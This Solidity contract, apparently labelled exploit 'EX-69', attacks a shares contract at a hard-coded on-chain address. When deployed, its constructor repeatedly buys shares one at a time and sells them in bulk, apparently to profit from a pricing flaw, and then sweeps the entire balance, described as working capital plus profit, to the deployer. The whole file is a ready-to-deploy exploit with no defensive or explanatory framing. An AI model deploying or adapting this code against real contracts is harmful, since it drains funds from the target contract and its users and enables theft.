// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IOldShares {
    function getBuyPriceAfterFee(uint256 channelId, uint256 amount) external view returns (uint256);
    function buyShares(uint256 channelId, uint256 amount) external payable;
    function sellShares(uint256 channelId, uint256 amount) external payable;
}

/// @notice Single-transaction constructor executor for EX-69.
/// Sends all proceeds (working capital + profit) back to the deploying EOA.
contract ChainchatAtom {
    address constant OLD = 0x7b4bc828F63E7CA723c1365aF824d002049E5e74;
    address payable public immutable beneficiary;

    constructor() payable {
        beneficiary = payable(msg.sender);
        _cycle(1, 4);
        _cycle(1, 3);
        _cycle(1, 2);
        _cycle(1, 2);
        (bool ok,) = beneficiary.call{value: address(this).balance}("");
        require(ok, "sweep");
    }

    receive() external payable {}

    function _cycle(uint256 channelId, uint256 amount) internal {
        for (uint256 i = 0; i < amount; ++i) {
            uint256 cost = IOldShares(OLD).getBuyPriceAfterFee(channelId, 1);
            IOldShares(OLD).buyShares{value: cost}(channelId, 1);
        }
        IOldShares(OLD).sellShares(channelId, amount);
    }
}
